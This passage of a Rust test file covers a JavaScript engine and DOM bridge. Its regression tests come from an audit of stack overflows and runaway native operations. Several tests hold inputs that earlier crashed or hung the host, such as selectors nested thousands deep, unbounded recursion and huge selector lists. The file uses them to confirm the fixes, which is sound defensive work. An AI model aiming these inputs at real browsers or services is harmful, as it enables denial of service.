    for (href, icons) in [("https://a.test/deep/page.html", &[r#"["https://a.test/favicon.ico"]"#][..]), ("file:///site/page.html", &[])] {
        let w = World::new();
        w.call("__lily_load", &page(href, ""));
        w.call("__lily_run", "");
        assert_eq!(w.host.icons, icons, "{href}");
    }
}

/// How much of this thread's stack is left below here (Windows).
#[cfg(windows)]
#[inline(never)]
fn thread_stack_left() -> usize {
    #[link(name = "kernel32")]
    unsafe extern "system" {
        fn GetCurrentThreadStackLimits(low: *mut usize, high: *mut usize);
    }
    let here = 0u8;
    let at = std::hint::black_box(&here) as *const u8 as usize;
    let (mut low, mut high) = (0usize, 0usize);
    // SAFETY: two out-parameters.
    unsafe { GetCurrentThreadStackLimits(&mut low, &mut high) };
    at.saturating_sub(low)
}

/// Uses this thread's stack down to `floor` bytes left, a frame of some 300 bytes at a time.
#[cfg(windows)]
#[inline(never)]
fn burn_stack_to(floor: usize) -> u64 {
    let mut frame = [0u8; 256];
    frame[floor & 0xff] = 1;
    let frame = std::hint::black_box(frame);
    if thread_stack_left() <= floor { frame[0] as u64 } else { burn_stack_to(floor) + frame[1] as u64 }
}

#[cfg(windows)]
thread_local! {
    /// The least stack left seen in a host call, and how much each such call uses of it (bytes).
    static LEAST_LEFT: std::cell::Cell<usize> = const { std::cell::Cell::new(usize::MAX) };
    static HOST_USES: std::cell::Cell<usize> = const { std::cell::Cell::new(0) };
}

/// A host that, asked anything, notes the stack left and uses `HOST_USES` of it, as a reflow under the script's frames
/// does, when that much is left (an overflow would end the test process, which fails it).
#[cfg(windows)]
unsafe extern "C" fn deep_host(_: *mut c_void, _: *mut Lfjs, _: *const c_char, _: usize, _: *const c_char, _: usize) -> c_int {
    let left = thread_stack_left();
    LEAST_LEFT.with(|l| l.set(l.get().min(left)));
    let uses = HOST_USES.with(|u| u.get());
    if uses > 0 && left > uses + (64 << 10) {
        std::hint::black_box(burn_stack_to(left - uses));
    }
    0
}

#[cfg(windows)]
#[test]
fn a_host_called_at_the_scripts_deepest_keeps_its_reserve_under_them() {
    // The audit's counter-check of 2026-11-25, C-1: FrogLight gives the world a stack size of 0 on its main thread of
    // 64 MiB, which N4 took as all but 256 KiB; a script recursing to its limit then asking for a box had the host lay
    // the page out in what was left, and a reflow of 500 levels takes 1 to 2 MiB: a 6 KB page ended FrogLight. 0 is
    // QuickJS's 1 MiB again, and the host keeps half of the stack left, 4 MiB once that is more than 8 (lilyjs.c,
    // HOST_RESERVE). Each case: the thread, the size the host gives, the least the host must have left in a call at the
    // script's deepest, what it then uses (3 MiB as a reflow would; a third of a 1 MiB thread, the C# host's).
    for (thread, size, least, uses) in [(64usize << 20, 0usize, 60usize << 20, 3usize << 20), (16 << 20, 15 << 20, 4 << 20, 3 << 20), (1 << 20, 1 << 20, 440 << 10, 340 << 10)] {
        let (left, depth) = std::thread::Builder::new()
            .stack_size(thread)
            .spawn(move || {
                HOST_USES.with(|u| u.set(uses));
                let js = unsafe { lfjs_new(Some(deep_host), std::ptr::null_mut(), 64 << 20, size, LFJS_DOM) };
                assert!(!js.is_null());
                unsafe { lfjs_set_budget(js, 30_000) };
                LEAST_LEFT.with(|l| l.set(usize::MAX));
                let code = "let depth = 0; function f(n) { try { return f(n + 1) } catch (e) { depth = n; console.log('deepest'); return n } } f(0); String(depth)";
                let status = unsafe { lfjs_eval(js, code.as_ptr().cast(), code.len(), c"deep.js".as_ptr(), 0) };
                assert_eq!(status, LFJS_OK);
                let mut length = 0usize;
                let p = unsafe { lfjs_text(js, &mut length) };
                let depth: usize = unsafe { std::str::from_utf8(std::slice::from_raw_parts(p as *const u8, length)) }.unwrap().parse().unwrap();
                unsafe { lfjs_free(js) };
                (LEAST_LEFT.with(|l| l.get()), depth)
            })
            .unwrap()
            .join()
            .unwrap();
        assert!(left >= least, "thread {thread}, size {size}: {} KiB left to the host at depth {depth}", left >> 10);
        assert!(depth > 50, "thread {thread}, size {size}: scripts recursed {depth} deep");
    }
}

#[test]
fn a_selector_nested_past_the_bound_is_invalid_for_every_query_on_a_small_stack() {
    // The audit's counter-check of 2026-11-25, C-2: :is( nested 1,000 deep through querySelector overflowed a thread of
    // 1 MiB (100,000 the C# host's), as did :not(, :has(, :where( and :nth-child(2n of. Nested past the compiler's
    // bound, a forgiving :is() or :where() matches nothing there, the others are a SyntaxError, from every query.
    std::thread::Builder::new()
        .stack_size(1 << 20)
        .spawn(|| {
            let w = World::new();
            // (Its depth is what is looked at: a debug build reads the 40 selectors in more than World's 2 s.)
            unsafe { lfjs_set_budget(w.js, 30_000) };
            w.call("__lily_load", PAGE);
            w.call("__lily_run", "");
            let answer = w.eval(
                "document.body.innerHTML = '<p id=leaf>x</p>'; const leaf = document.getElementById('leaf');
                 const nested = (open, n) => open.repeat(n) + 'p' + ')'.repeat(n);
                 const what = (f) => { try { const r = f(); return r === null ? 'null' : typeof r === 'object' ? 'list ' + r.length : String(r) } catch (e) { return e.name } };
                 [':is(', ':where(', ':not(', ':has(', ':nth-child(2n of '].map(open => [1000, 100000].map(n => {
                   const s = nested(open, n);
                   return [what(() => document.querySelector(s)), what(() => document.querySelectorAll(s)), what(() => leaf.matches(s)), what(() => leaf.closest(s))].join(' ');
                 }).join(' / ')).join(' | ') + ' | ' + what(() => document.querySelector(nested(':is(', 63)).id)",
            );
            assert_eq!(
                answer,
                "null list 0 false null / null list 0 false null | null list 0 false null / null list 0 false null | \
                 SyntaxError SyntaxError SyntaxError SyntaxError / SyntaxError SyntaxError SyntaxError SyntaxError | \
                 SyntaxError SyntaxError SyntaxError SyntaxError / SyntaxError SyntaxError SyntaxError SyntaxError | \
                 SyntaxError SyntaxError SyntaxError SyntaxError / SyntaxError SyntaxError SyntaxError SyntaxError | leaf"
            );
        })
        .unwrap()
        .join()
        .unwrap();
}

#[test]
fn a_page_nested_deep_is_loaded_on_a_small_stack() {
    // The audit's counter-check of 2026-11-25, C-1 (its mutant M8): the bridge built a page's tree by a call a level,
    // 500 frames of the scripts' stack before any of them ran. From a stack of the lists being built, a page of 600
    // nested divs loads on a thread of 1 MiB, the scripts given its 1 MiB as the C# host gives it.
    std::thread::Builder::new()
        .stack_size(1 << 20)
        .spawn(|| {
            let mut divs = String::new();
            for i in 0..600 {
                divs.push_str(&format!(r#"{{"i":{},"t":"div","a":{{}},"c":["#, 4 + i));
            }
            divs.push_str(r#"{"i":700,"x":"deep"}"#);
            divs.push_str(&"]}".repeat(600));
            let page = format!(
                r##"{{"href":"file:///site/deep.html","name":"","viewport":[400,300,1],"document":{{"i":0,"t":"#document","c":[{{"i":1,"t":"html","a":{{}},"c":[{{"i":2,"t":"head","a":{{}},"c":[]}},{{"i":3,"t":"body","a":{{}},"c":[{divs}]}}]}}]}}}}"##
            );
            let w = World::new();
            w.call("__lily_load", &page);
            w.call("__lily_run", "");
            assert_eq!(w.eval("document.querySelectorAll('div').length + ' ' + document.body.textContent"), "600 deep");
        })
        .unwrap()
        .join()
        .unwrap();
}

#[test]
fn a_long_native_query_stops_at_the_scripts_budget() {
    // The audit's counter-check of 2026-11-25, C-2-bis: the scripts' budget did not stop the native operations (a list of
    // 100,000 selectors through querySelectorAll on 3,000 elements took 293 s). They look at it now, and stop: the
    // script is stopped as it goes on (World's budget: 2 s).
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("for (let i = 0; i < 3000; i++) document.body.appendChild(document.createElement('div')); 1");
    let code = "const list = []; for (let i = 0; i < 100000; i++) list.push('section.c' + i + ' div'); document.querySelectorAll(list.join(',')).length";
    let t = crate::cputime::now();
    let status = unsafe { lfjs_eval(w.js, code.as_ptr().cast(), code.len(), c"long.js".as_ptr(), 0) };
    assert_ne!(status, LFJS_OK, "{}", w.text());
    let had = crate::cputime::now() - t;
    assert!(had < std::time::Duration::from_secs(10), "{had:?}");
    // The world goes on.
    assert_eq!(w.eval("document.querySelectorAll('div').length > 3000"), "true");
}

#[test]
fn nested_pseudo_classes_stop_at_the_scripts_budget_too() {
    // The audit of 2026-11-25, E-3: each nested match (:is, :not, :has, :nth-child of S) counted its steps from zero and
    // never looked at the budget, nor did :has()'s walk and :nth-child's: `div:has(div:has(div:has(div:has(span))))` on
    // 200 levels ran past 270 s against a budget of 5, the nested :nth-child on 2,000 siblings 38 s. One tally a thread
    // now, every nested call in it: each stops near the budget (World's: 2 s), and the world goes on.
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let cases = [
        ("{ let at = document.body; for (let i = 0; i < 200; i++) { const d = document.createElement('div'); at.appendChild(d); at = d; } }", "div:has(div:has(div:has(div:has(span))))"),
        ("{ const s = document.createElement('section'); for (let i = 0; i < 2000; i++) s.appendChild(document.createElement('i')); document.body.appendChild(s); }", ":nth-child(2n of :nth-child(2n of :nth-child(2n of i)))"),
        ("{ let at = document.body; for (let i = 0; i < 30; i++) { const d = document.createElement('div'); at.appendChild(d); at = d; } }", &format!("{}span div{} div", ":is(".repeat(10), ") div".repeat(10))),
    ];
    for (setup, selector) in cases {
        w.eval("document.body.textContent = ''; 1");
        w.eval(setup);
        let code = format!("document.querySelectorAll('{selector}').length");
        let t = crate::cputime::now();
        let status = unsafe { lfjs_eval(w.js, code.as_ptr().cast(), code.len(), c"nested.js".as_ptr(), 0) };
        let elapsed = crate::cputime::now() - t;
        assert!(elapsed < std::time::Duration::from_secs(6), "{selector}: {elapsed:?}");
        // Stopped (it throws), or done within the budget.
        assert!(status != LFJS_OK || elapsed < std::time::Duration::from_secs(2), "{selector}: {status}, {elapsed:?}");
    }
    // The stop holds only until the budget is set again: the next script matches.
    assert_eq!(w.eval("document.body.textContent = ''; document.body.appendChild(document.createElement('p')); document.querySelectorAll('p:not(:has(span))').length"), "1");
}

#[test]
fn the_parser_nests_no_deeper_than_blinks_and_a_deep_insertion_comes_in_records_the_hosts_read() {
    // The audit's counter-check of 2026-11-25, M-4. innerHTML, DOMParser, a template or insertAdjacentHTML built 20,000
    // levels, where Blink's parser puts what is past 512 open elements beside the current one, as the compilers do. And
    // a subtree a script inserted at once came as one record as deep as it: FrogLight's JSON reads 512 levels (some 254
    // elements) and refused it whole, the C# host read 2,048 and capped it at 514. Now no record nests more than
    // RECORD_DEPTH elements, what is under the deepest following in records of its own.
    std::thread::Builder::new()
        .stack_size(1 << 20)
        .spawn(|| {
            let w = World::new();
            // (Its depth is what is looked at: a debug build on a busy machine takes more than World's 2 s.)
            unsafe { lfjs_set_budget(w.js, 30_000) };
            w.call("__lily_load", PAGE);
            w.call("__lily_run", "");
            // The deepest path follows the first children: what is past the bound goes beside, after them.
            let depth = "(root) => { let n = 0; for (let at = root.firstElementChild; at; at = at.firstElementChild) n++; return n; }";
            assert_eq!(
                w.eval(&format!("const depth = {depth}; const d = document.createElement('div'); d.innerHTML = '<div>'.repeat(5000); [depth(d) <= 512, depth(d) >= 500, d.querySelectorAll('div').length].join(' ')")),
                "true true 5000"
            );
            assert_eq!(
                w.eval(&format!("{{ const depth = {depth}; const doc = new DOMParser().parseFromString('<div>'.repeat(5000), 'text/html'); depth(doc.body) <= 512 }}")),
                "true"
            );
            // A subtree 1,000 deep put in at once.
            w.call("__lily_mutations", "");
            w.eval("{ const top = document.createElement('section'); let at = top; for (let i = 1; i < 1000; i++) { const d = document.createElement('div'); at.appendChild(d); at = d; } document.body.appendChild(top); }");
            let records = w.call("__lily_mutations", "");
            // Each record's deepest nesting of JSON, outside its strings.
            let mut deepest = Vec::new();
            let (mut level, mut most, mut in_string, mut escaped) = (0usize, 0usize, false, false);
            for c in records.chars() {
                if in_string {
                    match c {
                        _ if escaped => escaped = false,
                        '\\' => escaped = true,
                        '"' => in_string = false,
                        _ => {}
                    }
                    continue;
                }
                match c {
                    '"' => in_string = true,
                    '{' | '[' => {
                        level += 1;
                        most = most.max(level);
                    }
                    '}' | ']' => {
                        level -= 1;
                        // A record closed (the array of records is level 1).
                        if level == 1 {
                            deepest.push(most);
                            most = 0;
                        }
                    }
                    _ => {}
                }
            }
            assert!(deepest.len() >= 5, "{} records", deepest.len());
            assert!(deepest.iter().all(|&d| d <= 2 * dom::RECORD_DEPTH + 4), "{deepest:?}");
            assert_eq!(records.matches("\"t\":\"div\"").count() + records.matches("\"t\":\"section\"").count(), 1000);
        })
        .unwrap()
        .join()
        .unwrap();
}

// An iframe's page of its page's origin, in its page's world.
#[path = "tests_pages.rs"]
mod tests_pages;
// Modal dialogs and popovers: focus, Escape, light dismiss, what is inert.
#[path = "tests_autofocus.rs"]
mod autofocus;
#[path = "tests_composition.rs"]
mod composition;
#[path = "tests_editing.rs"]
mod editing;
#[path = "tests_validity.rs"]
mod validity;
#[path = "tests_pressed.rs"]
mod pressed;
#[path = "tests_menu.rs"]
mod menu;
#[path = "tests_field_caret.rs"]
mod field_caret;
#[path = "tests_fields.rs"]
mod fields;
#[path = "tests_focus_shown.rs"]
mod focus_shown;
#[path = "tests_slider.rs"]
mod slider;
#[path = "tests_top_layer.rs"]
mod top_layer;
#[path = "tests_typed_focus.rs"]
mod typed_focus;

// Canvas (toDataURL, toBlob, ImageData, OffscreenCanvas, ImageBitmap, taint, bounds) and WebAssembly.
#[path = "tests_media.rs"]
mod media;

// WebGL in a page (src/webgl.js, native/lilyframe-webgl): drawing, checks, memory, loss, two canvases, the page's end.
#[cfg(feature = "webgl")]
#[path = "tests_webgl.rs"]
mod webgl_page;

// document.write while the page is read: written scripts run as the parser's (src/dom/js/09-host.js).
#[path = "tests_document_write.rs"]
mod document_write;

// The 2D canvas's strokes and text drawn (src/canvas2d.rs, src/canvas_text.rs, src/dom/js/0864-canvas.js).
#[path = "tests_canvas_draw.rs"]
mod canvas_draw;
// SVG images on a canvas, beside Edge's (src/image/svg.rs, src/dom/js/0864-canvas.js).
#[path = "tests_canvas_svg.rs"]
mod canvas_svg;

// Pointer Lock (src/dom/js/09-host.js).
#[path = "tests_ticked.rs"]
mod ticked;
#[path = "tests_hidden_page.rs"]
mod hidden_page;
// DOMMatrix, DOMQuad, SVG's numbers (0861-geometry.js, 0862-svg-geometry.js).
#[path = "tests_geometry.rs"]
mod geometry;
#[path = "tests_pointer_lock.rs"]
mod pointer_lock;

// What a realm reads of the stack while another realm calls it (C2-ter).
#[path = "tests_frames.rs"]
mod frames;

// Whose error a microtask's exception is, when another realm's checkpoint runs it (the C2-ter audit's "Non vérifié").
#[path = "tests_microtask_realms.rs"]
mod microtask_realms;

#[test]
fn match_media_reads_math_as_the_compiler_does() {
    // The audit's counter-check of 2026-11-25, a weak point: matchMedia read no calc() ((min-width: calc(1px)) was false)
    // where the compiler applies it (f3bb883). As the compiler's media_length: px, em and rem at 16 px, vw and vh the
    // viewport's (400 by 300 here), calc(), min(), max(), clamp(); a percentage is none, and so the query matches nothing,
    // `not` or not; 99 levels of parentheses read, 100 not; a hundred thousand at once.
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let queries = [
        ("(min-width: calc(1px))", true),
        ("(max-width: calc(399px + 1px))", true),
        ("(max-width: calc(399px))", false),
        ("(min-width: calc(50vw))", true),
        ("(max-width: calc(100vw - 1px))", false),
        ("(min-width: calc(2em * 12.5))", true),
        ("(min-width: min(10px, 2em)) and (max-width: max(1px, 25em))", true),
        ("(max-width: clamp(100px, 50vw, 300px))", false),
        ("(min-width: calc(1px + 0%))", false),
        ("not (min-width: calc(1%))", false),
        ("(min-width: calc(1))", false),
        ("(min-width: 25em)", true),
        ("(min-width: 401px)", false),
    ];
    for (query, matches) in queries {
        assert_eq!(w.eval(&format!("matchMedia('{query}').matches")), matches.to_string(), "{query}");
    }
    let nested = |n: usize| format!("{}1px{}", "calc(".repeat(n), ")".repeat(n));
    assert_eq!(w.eval(&format!("matchMedia('(min-width: {})').matches", nested(99))), "true");
    assert_eq!(w.eval(&format!("matchMedia('(min-width: {})').matches", nested(100))), "false");
    assert_eq!(w.eval("const n = 100000; matchMedia('(min-width: ' + 'calc('.repeat(n) + '1px' + ')'.repeat(n) + ')').matches"), "false");
}

#[test]
fn a_long_native_walk_stops_at_the_scripts_budget() {
    // The audit's counter-check of 2026-11-25: of the native operations only the selector queries looked at the scripts'
    // budget. A tree's text, its serialisations, a deep copy, its elements and a parse walk all of it: on a tree of a
    // quarter of a million nodes or more each stops past the budget (1 ms here) and the script is stopped, instead of
    // running on.
    let w = World::with_memory(1 << 30);
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    // The tree is built by copies, out of the page, whose steps for each element put in are the bridge's own JavaScript.
    const AMPLE: u32 = 30_000;
    unsafe { lfjs_set_budget(w.js, AMPLE) };
    let mut doublings = 17;
    w.eval(&format!("globalThis.many = 2 ** {doublings}; globalThis.big = document.createElement('div'); big.innerHTML = '<p>x</p>'; for (let i = 0; i < {doublings}; i++) big.appendChild(big.cloneNode(true)); ''"));
    let walk = |code: &str, budget: u32| {
        // (One element more each time: what a collection counted is kept as long as no element comes or goes.)
        unsafe { lfjs_set_budget(w.js, AMPLE) };
        w.eval("big.append(document.createElement('i')); ''");
        unsafe { lfjs_set_budget(w.js, budget) };
        let t = crate::cputime::now();
        let status = unsafe { lfjs_eval(w.js, code.as_ptr().cast(), code.len(), c"walk.js".as_ptr(), 0) };
        (status, crate::cputime::now() - t)
    };
    for code in [
        "big.textContent.length",
        "big.innerHTML.length",
        "big.outerHTML.length",
        "big.cloneNode(true) ? 1 : 0",
        "big.getElementsByTagName('p').length",
        "document.createElement('div').innerHTML = '<b>x</b>'.repeat(many)",
    ] {
        // (The best of three: a busy machine makes any walk look long.)
        let best = |budget: u32, ends: bool| {
            let took = (0..3).map(|_| {
                let (status, took) = walk(code, budget);
                assert_eq!(status == LFJS_OK, ends, "{code}, a budget of {budget} ms: {} {} in {took:?}", w.text(), w.error());
                took
            });
            took.min().unwrap()
        };
        // A walk that ends about its budget proves nothing (V8's in release went through this tree's elements in less than the
        // millisecond): the tree is doubled, four times at most, until it takes five times as long on this machine.
        let mut whole = best(AMPLE, true);
        while whole < std::time::Duration::from_millis(5) {
            assert!(doublings < 21, "{code}: {whole:?}, too quick on this machine for a budget of 1 ms, 2^{doublings} paragraphs");
            unsafe { lfjs_set_budget(w.js, AMPLE) };
            w.eval("many *= 2; big.appendChild(big.cloneNode(true)); ''");
            doublings += 1;
            whole = best(AMPLE, true);
        }
        // The script is stopped once the call is back, however long that took: the walk itself must have stopped.
        let stopped = best(1, false);
        assert!(stopped < whole / 2, "{code}: {stopped:?} with a budget of 1 ms, {whole:?} without");
    }
    unsafe { lfjs_set_budget(w.js, 2000) };
    assert_eq!(w.eval("1 + 1"), "2");
}

thread_local! {
    /// The world a host call enters from another one's script (`enter-the-other-world`), and how that went.
    static OTHER_WORLD: std::cell::Cell<*mut Lfjs> = const { std::cell::Cell::new(std::ptr::null_mut()) };
    static OTHER_RAN: std::cell::Cell<Option<(c_int, std::time::Duration)>> = const { std::cell::Cell::new(None) };
    /// The native operations' deadline the thread had once the other world was left (`visit-the-other-world`).
    static OTHER_LEFT: std::cell::Cell<Option<Option<std::time::Duration>>> = const { std::cell::Cell::new(None) };
}

/// A host that answers nothing (a world without a page).
unsafe extern "C" fn quiet_host(_: *mut c_void, _: *mut Lfjs, _: *const c_char, _: usize, _: *const c_char, _: usize) -> c_int {
    0
}

#[test]
fn each_long_native_walk_stops_at_the_budget_itself() {
    // The audit's counter-check of 2026-11-26 (its mutants B10 to B13 survived): with the scripts' budget at 1 ms the
    // engine stopped the script right after a walk, so no test saw whether the walk itself had stopped. Here the walks
    // are run natively on 20,000 paragraphs, the budget spent: a tree's text, its serialisation, a deep copy, its
    // elements and a streaming parse each stop part way (4,096 steps), and go to their end when there is no budget.
    // A streaming parse the budget stopped says so (status 4), for good, where it answered "more input wanted" and,
    // with `last`, the rest of its input was dropped as if parsed.
    use dom::ffi::{lfdom_elements, lfdom_free, lfdom_new, lfdom_stream_open, lfdom_stream_write};
    let n = 20_000;
    let w = lfdom_new();
    let body = unsafe {
        let d = &mut (*w).dom;
        let main = d.main;
        dom::treebuilder::parse_document(d, main, &format!("<body>{}", "<p>x</p>".repeat(n)), true);
        d.query(main, "body", false).unwrap()[0]
    };
    let chunk = "<i>y</i>".repeat(n);
    // [text, serialisation, copy, elements, the stream's status, its next status]
    let walks = || -> [usize; 6] {
        let d = unsafe { &mut (*w).dom };
        let text = d.text_content(body).len();
        let html = d.serialize_outer(body).len();
        let main = d.main;
        let copy = d.clone_node(body, true, main);
        let copied = d.descendants(copy).count();
        let sink = d.create_element(main, dom::NS_HTML, "", "div");
        let mut elements = 0usize;
        unsafe { lfdom_elements(w, body, 0, c"".as_ptr(), 0, &mut elements) };
        let stream = unsafe { lfdom_stream_open(w, sink, sink, 0, 1, 0, 0) };
        let status = |last: u32, chunk: &str| unsafe {
            let mut length = 0usize;
            let out = lfdom_stream_write(w, stream, chunk.as_ptr().cast(), chunk.len(), last, &mut length);
            *out.add(length - 2) as usize
        };
        let first = status(0, &chunk);
        dom::set_native_budget(0);
        let next = status(1, "");
        [text, html, copied, elements, first, next]
    };
    dom::set_native_budget(0);
    let whole = walks();
    assert!(whole[0] == n && whole[1] > 8 * n && whole[2] >= 2 * n && whole[3] >= n && whole[4..] == [0, 3], "{whole:?}");
    dom::set_native_budget(1);
    crate::cputime::tests::work(std::time::Duration::from_millis(5));
    let stopped = walks();
    for (i, what) in ["the text", "the serialisation", "the copy", "the elements"].iter().enumerate() {
        assert!(stopped[i] < whole[i] / 2, "{what} went on past the budget: {stopped:?}, {whole:?}");
    }
    assert_eq!(stopped[4..], [4, 4], "the stream stopped at the budget");
    unsafe { lfdom_free(w) };
}

/// The budget is of a processor's time, not of the wall's: a script whose thread was given nothing for longer than it goes on, one
/// that loops is stopped once it has had its budget, and the next runs.
#[test]
fn a_script_given_no_processor_is_not_stopped() {
    let w = World::new();
    unsafe { lfjs_set_budget(w.js, 200) };
    for _ in 0..2 {
        assert_eq!(w.eval("console.log('wait-without-a-processor'); var n = 0; for (let i = 0; i < 100000; i++) n += i; 'went on ' + n"), "went on 4999950000");
        let code = "for (;;) {}";
        let (began, had) = (std::time::Instant::now(), crate::cputime::now());
        let status = unsafe { lfjs_eval(w.js, code.as_ptr().cast(), code.len(), c"loop.js".as_ptr(), 0) };
        let had = crate::cputime::now() - had;
        assert_eq!(status, LFJS_INTERRUPTED);
        assert!(had >= std::time::Duration::from_millis(190) && had < std::time::Duration::from_millis(1500), "{had:?} of a processor, {:?} on the wall", began.elapsed());
    }
}

#[test]
fn a_copy_stopped_at_the_budget_is_not_answered() {
    // The audit's counter-check of 2026-11-26 (its mutant B16 survived): a deep copy the budget stopped part way was
    // handed to the script as if whole when dombind.c did not look (the engine stopped the script soon after, so no test
    // saw it). Here only the native budget is spent (by the host call before), the script's own holds: the copy throws.
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("globalThis.big = document.createElement('div'); big.innerHTML = '<p>x</p>'.repeat(20000); 1");
    let code = "console.log('spend-the-native-budget'); let r; try { r = 'answered with ' + big.cloneNode(true).childNodes.length } catch (e) { r = 'stopped' } r";
    let status = unsafe { lfjs_eval(w.js, code.as_ptr().cast(), code.len(), c"copy.js".as_ptr(), 0) };
    assert!(status != LFJS_OK || w.text() == "stopped", "{status}: {}", w.text());
    assert_eq!(w.eval("String(big.cloneNode(true).childNodes.length)"), "20000");
}

#[cfg(not(feature = "v8"))]
#[test]
fn a_world_entered_from_another_runs_no_longer_than_the_one_around_it() {
    // The audit's counter-check of 2026-11-26, a weak point: the innermost world's budget replaced the outer one's, so an
    // outer world of 3 s that entered an inner one of 60 s waited 60 s, and without an inner budget the inner script
    // went to its end. The earlier of the two deadlines holds now (lilyjs.c, enter; V8 aborts entering another isolate
    // from a callback, so QuickJS alone). The inner world here loops 8 s, the outer's budget is 300 ms.
    let outer = World::new();
    let inner = World::new();
    for inner_budget in [20_000, 0] {
        unsafe { lfjs_set_budget(inner.js, inner_budget) };
        unsafe { lfjs_set_budget(outer.js, 300) };
        OTHER_WORLD.with(|o| o.set(inner.js));
        OTHER_RAN.with(|r| r.set(None));
        let code = "console.log('enter-the-other-world'); 1";
        unsafe { lfjs_eval(outer.js, code.as_ptr().cast(), code.len(), c"outer.js".as_ptr(), 0) };
        let (status, took) = OTHER_RAN.with(|r| r.get()).expect("the inner world was entered");
        assert_eq!(status, LFJS_INTERRUPTED, "inner budget {inner_budget}: took {took:?}");
        assert!(took < std::time::Duration::from_secs(4), "inner budget {inner_budget}: {took:?}");
        // Each world's own budget back after.
        assert_eq!(dom::native_deadline(), None);
        unsafe { lfjs_set_budget(outer.js, 2000) };
        unsafe { lfjs_set_budget(inner.js, 2000) };
        assert_eq!(inner.eval("(() => { const u = Date.now(); while (Date.now() - u < 500) {} return 'own budget' })()"), "own budget");
        assert_eq!(outer.eval("1 + 1"), "2");
    }
    OTHER_WORLD.with(|o| o.set(std::ptr::null_mut()));
}

#[cfg(not(feature = "v8"))]
#[test]
fn a_world_left_puts_back_the_deadline_of_the_world_around_it() {
    // The main-fusion audit of 2026-11-26, depth-bounds' mutant J1 (lilyjs.c, leave: no deadline put back, where the one
    // of the world around it is): it was killed only by a test that fails now and then. A world A of a budget of 300 ms
    // enters a world B from a host call (B's own budget 20 s); B comes back at once. The thread's native deadline is
    // A's again (not none), so when A's budget has gone by meanwhile (the host call waits past it), A's long
    // querySelectorAll is not answered whole. Deterministic: the deadline is read when B is left, and the walk runs
    // after A's budget, whatever the machine's load. (QuickJS: V8 aborts entering another isolate from a callback.)
    let outer = World::new();
    let inner = World::new();
    outer.call("__lily_load", PAGE);
    outer.call("__lily_run", "");
    outer.eval("globalThis.big = document.createElement('div'); big.innerHTML = '<p>x</p>'.repeat(20000); document.body.append(big); 1");
    unsafe { lfjs_set_budget(inner.js, 20_000) };
    unsafe { lfjs_set_budget(outer.js, 300) };
    OTHER_WORLD.with(|o| o.set(inner.js));
    OTHER_LEFT.with(|d| d.set(None));
    let started = dom::scripts_now();
    let code = "console.log('visit-the-other-world then-wait-past-the-budget'); let r; try { r = 'answered ' + big.querySelectorAll('p').length } catch (e) { r = 'stopped' } r";
    let status = unsafe { lfjs_eval(outer.js, code.as_ptr().cast(), code.len(), c"outer.js".as_ptr(), 0) };
    let left = OTHER_LEFT.with(|d| d.get()).expect("the other world was entered");
    OTHER_WORLD.with(|o| o.set(std::ptr::null_mut()));
    let deadline = left.expect("the deadline of the world around it put back when the other world was left");
    // (A's: about 300 ms after its entry, not B's 20 s.)
    assert!(deadline <= started + std::time::Duration::from_millis(1000), "{:?} after the entry", deadline - started);
    assert!(status != LFJS_OK || outer.text() == "stopped", "{status}: {}", outer.text());
    // Each world's own budget again after.
    assert_eq!(dom::native_deadline(), None);
    unsafe { lfjs_set_budget(outer.js, 5000) };
    assert_eq!(outer.eval("String(big.querySelectorAll('p').length)"), "20000");
}

#[test]
fn no_world_is_made_or_entered_on_a_thread_with_too_little_stack() {
    // The audit's counter-check of 2026-11-26, a weak point: on a thread of 64 or 48 KiB V8 overflowed the thread making
    // the world, ending the process. With less than MIN_STACK left (96 KiB) no world is made, under both engines; a
    // thread of 256 KiB makes one and runs it.
    let made = |kib: usize| {
        std::thread::Builder::new()
            .stack_size(kib << 10)
            .spawn(|| {
                let js = unsafe { lfjs_new(Some(quiet_host), std::ptr::null_mut(), 64 << 20, 0, LFJS_DOM) };
                if js.is_null() {
                    return None;
                }
                let code = "String(typeof document)";
                let status = unsafe { lfjs_eval(js, code.as_ptr().cast(), code.len(), c"small.js".as_ptr(), 0) };
                unsafe { lfjs_free(js) };
                Some(status)
            })
            .unwrap()
            .join()
            .unwrap()
    };
    assert_eq!(made(64), None);
    assert_eq!(made(256), Some(LFJS_OK));
    // V8: a world made elsewhere is not entered from such a thread either (V8's own C++ would overflow it).
    #[cfg(feature = "v8")]
    {
        let js = unsafe { lfjs_new(Some(quiet_host), std::ptr::null_mut(), 64 << 20, 0, 0) } as usize;
        assert_ne!(js, 0);
        let status = std::thread::Builder::new()
            .stack_size(64 << 10)
            .spawn(move || {
                let code = "1 + 1";
                unsafe { lfjs_eval(js as *mut Lfjs, code.as_ptr().cast(), code.len(), c"small.js".as_ptr(), 0) }
            })
            .unwrap()
            .join()
            .unwrap();
        assert_eq!(status, LFJS_EXCEPTION);
        let code = "1 + 1";
        assert_eq!(unsafe { lfjs_eval(js as *mut Lfjs, code.as_ptr().cast(), code.len(), c"big.js".as_ptr(), 0) }, LFJS_OK);
        unsafe { lfjs_free(js as *mut Lfjs) };
    }
}

#[test]
fn the_stack_the_host_asks_for_is_its_scripts() {
    // The audit's counter-check of 2026-11-26 (its mutant V3 survived): no test asked for more than the 1 MiB given when
    // the host asks for nothing, so V8 could ignore the size asked. On a thread of 32 MiB, scripts given 8 MiB recurse
    // more than four times as deep as with the default.
    let depths = std::thread::Builder::new()
        .stack_size(32 << 20)
        .spawn(|| {
            [0usize, 8 << 20].map(|size| {
                let js = unsafe { lfjs_new(Some(quiet_host), std::ptr::null_mut(), 256 << 20, size, 0) };
                assert!(!js.is_null());
                unsafe { lfjs_set_budget(js, 30_000) };
                let code = "let depth = 0; function f(n) { try { return f(n + 1) } catch (e) { depth = n; return n } } f(0); String(depth)";
                let status = unsafe { lfjs_eval(js, code.as_ptr().cast(), code.len(), c"deep.js".as_ptr(), 0) };
                assert_eq!(status, LFJS_OK);
                let mut length = 0usize;
                let p = unsafe { lfjs_text(js, &mut length) };
                let depth: usize = unsafe { std::str::from_utf8(std::slice::from_raw_parts(p as *const u8, length)) }.unwrap().parse().unwrap();
                unsafe { lfjs_free(js) };
                depth
            })
        })
        .unwrap()
        .join()
        .unwrap();
    assert!(depths[1] > 4 * depths[0], "{depths:?}");
}

